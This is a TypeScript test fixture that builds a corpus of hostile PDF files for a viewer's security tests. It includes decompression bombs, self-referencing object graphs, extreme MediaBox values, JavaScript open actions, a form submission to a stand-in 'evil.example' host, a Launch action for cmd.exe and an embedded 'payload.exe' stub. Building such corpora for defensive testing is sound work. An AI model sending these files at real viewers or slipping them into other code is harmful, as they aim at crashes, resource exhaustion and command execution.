/**
 * Spec kit (never imported by production code): the hostile-PDF corpus of the Track B suite (32-SS4, Milestone 982, PD-225, PD-236), as hand-written bytes. It is the viewer-side twin of
 * `apps/hub/src/savesphere/pdf-export/hostile-pdfs.ts` (a workspace cannot import another's fixtures, so the shapes are written twice): every entry is a file a hostile sender could attach.
 */
const latin1 = (text: string): Buffer => Buffer.from(text, 'latin1');
const stream = (dict: string, data: Buffer | string): Buffer => {
  const body = typeof data === 'string' ? latin1(data) : data;
  return Buffer.concat([latin1(`<< ${dict} /Length ${body.length} >>\nstream\n`), body, latin1('\nendstream')]);
};

/** Objects (1-based) as a complete PDF with a classic cross-reference table. */
export function assemble(objects: Buffer[], root: number): Buffer {
  const parts: Buffer[] = [latin1('%PDF-1.4\n')];
  const offsets: number[] = [];
  let length = parts[0]!.length;
  objects.forEach((body, index) => {
    offsets.push(length);
    const chunk = Buffer.concat([latin1(`${index + 1} 0 obj\n`), body, latin1('\nendobj\n')]);
    parts.push(chunk);
    length += chunk.length;
  });
  const xref = [`xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`, ...offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`)].join('');
  parts.push(latin1(`${xref}trailer\n<< /Size ${objects.length + 1} /Root ${root} 0 R >>\nstartxref\n${length}\n%%EOF\n`));
  return Buffer.concat(parts);
}

function onePage(options: { catalog?: string; page?: string; mediaBox?: string; extra?: Array<Buffer | string> } = {}): Buffer {
  const objects: Buffer[] = [
    latin1(`<< /Type /Catalog /Pages 2 0 R ${options.catalog ?? ''} >>`),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1(`<< /Type /Page /Parent 2 0 R /MediaBox ${options.mediaBox ?? '[0 0 612 792]'} /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R ${options.page ?? ''} >>`),
    stream('', 'BT /F1 12 Tf 72 720 Td (Hostile but readable) Tj ET'),
    latin1('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>'),
  ];
  for (const extra of options.extra ?? []) objects.push(typeof extra === 'string' ? latin1(extra) : extra);
  return assemble(objects, 1);
}

/** A document with `count` real blank pages. */
export function manyPages(count: number, declared = count): Buffer {
  const objects: Buffer[] = [latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('')];
  const ids: number[] = [];
  for (let i = 0; i < (declared === count ? count : 1); i += 1) {
    objects.push(latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>'));
    ids.push(objects.length);
  }
  objects[1] = latin1(`<< /Type /Pages /Kids [${ids.map((id) => `${id} 0 R`).join(' ')}] /Count ${declared} >>`);
  return assemble(objects, 1);
}

export interface HostilePdf {
  name: string;
  bytes: () => Buffer;
}

/** `deflate` is zlib's `deflateSync` at level 9, handed in by the spec (a fixture of a portable package imports no Node module). */
export type Deflate = (data: Buffer) => Buffer;

export const hostilePdfCorpus = (deflate: Deflate): HostilePdf[] => [
  { name: 'declared page count of two billion', bytes: () => manyPages(1, 2_000_000_000) },
  { name: 'page tree that lists itself as a kid', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [2 0 R 3 0 R] /Count 2 >>'), latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
  ], 1) },
  { name: 'two page tree nodes that are each other\'s kid', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Pages /Parent 2 0 R /Kids [2 0 R 4 0 R] /Count 2 >>'), latin1('<< /Type /Page /Parent 3 0 R /MediaBox [0 0 612 792] >>'),
  ], 1) },
  { name: 'enormous MediaBox', bytes: () => onePage({ mediaBox: '[0 0 1000000000000000 1000000000000000]' }) },
  { name: 'MediaBox at the edge of the float range', bytes: () => onePage({ mediaBox: '[-1e308 -1e308 1e308 1e308]' }) },
  { name: 'empty and inverted MediaBox', bytes: () => onePage({ mediaBox: '[0 0 0 0]', page: '/CropBox [100 100 10 10]' }) },
  { name: 'UserUnit of a billion', bytes: () => onePage({ page: '/UserUnit 1000000000' }) },
  { name: 'object stream bomb', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'), latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
    stream('/Type /ObjStm /N 1000000000 /First 12 /Filter /FlateDecode', deflate(Buffer.alloc(200 * 1024 * 1024))),
  ], 1) },
  { name: 'object stream claiming more objects than it holds', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'), latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
    stream('/Type /ObjStm /N 2000000 /First 20', '10 0 11 5 << /A 1 >> << /B 2 >>'),
  ], 1) },
  { name: 'JavaScript and Launch actions', bytes: () => onePage({
    catalog: '/OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> /AA << /WC << /S /JavaScript /JS (app.alert\\(2\\)) >> >> /Names << /JavaScript << /Names [(boot) 6 0 R] >> >>',
    page: '/AA << /O << /S /JavaScript /JS (app.alert\\(3\\)) >> >> /Annots [7 0 R]',
    extra: ['<< /S /JavaScript /JS (this.submitForm\\("https://evil.example"\\)) >>', '<< /Type /Annot /Subtype /Link /Rect [10 10 100 40] /A << /S /Launch /F (cmd.exe) >> >>'],
  }) },
  { name: 'embedded executable file', bytes: () => onePage({
    catalog: '/Names << /EmbeddedFiles << /Names [(payload.exe) 6 0 R] >> >> /AF [6 0 R]',
    extra: ['<< /Type /Filespec /F (payload.exe) /UF (payload.exe) /EF << /F 7 0 R >> >>', stream('/Type /EmbeddedFile', 'MZ not a real executable')],
  }) },
  { name: 'array nested fifty thousand deep', bytes: () => onePage({ page: `/Deep ${'['.repeat(50_000)}${']'.repeat(50_000)}` }) },
  { name: 'indirect object that is a reference to itself', bytes: () => onePage({ page: '/Rotate 6 0 R', extra: ['6 0 R'] }) },
  { name: 'annotation appearance form that draws itself', bytes: () => onePage({
    page: '/Annots [6 0 R]',
    extra: ['<< /Type /Annot /Subtype /Square /Rect [10 10 90 90] /AP << /N 7 0 R >> >>', '<< /Type /XObject /Subtype /Form /BBox [0 0 80 80] /Resources << /XObject << /Me 7 0 R >> >> /Length 24 >>\nstream\n/Me Do 1 0 0 rg 0 0 5 5 re f\nendstream'],
  }) },
  { name: 'stream with a /Length far beyond the file', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'), latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>'),
    latin1('<< /Length 99999999999 >>\nstream\nBT ET\nendstream'),
  ], 1) },
  { name: 'content stream bomb', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'), latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'), latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>'),
    stream('/Filter /FlateDecode', deflate(Buffer.alloc(200 * 1024 * 1024))),
  ], 1) },
  { name: 'a image of a billion pixels', bytes: () => onePage({
    page: '/Resources << /XObject << /Im 6 0 R >> /Font << /F1 5 0 R >> >> /Contents 7 0 R',
    extra: [stream('/Type /XObject /Subtype /Image /Width 1000000 /Height 1000000 /ColorSpace /DeviceGray /BitsPerComponent 8', Buffer.from([0x80])), stream('', 'q 500 0 0 500 10 10 cm /Im Do Q')],
  }) },
  { name: 'header only', bytes: () => latin1('%PDF-1.7\n') },
  { name: 'header followed by binary noise', bytes: () => Buffer.concat([latin1('%PDF-1.4\n'), Buffer.from(Array.from({ length: 4096 }, (_, i) => (i * 131 + 7) % 256))]) },
];

/** A valid PDF cut at fractions of its length. */
export function truncations(whole: Uint8Array, fractions: readonly number[] = [0.05, 0.25, 0.5, 0.75, 0.9, 0.99]): HostilePdf[] {
  return fractions.map((f) => ({ name: `truncated at ${Math.round(f * 100)} percent`, bytes: () => Buffer.from(whole.subarray(0, Math.floor(whole.length * f))) }));
}
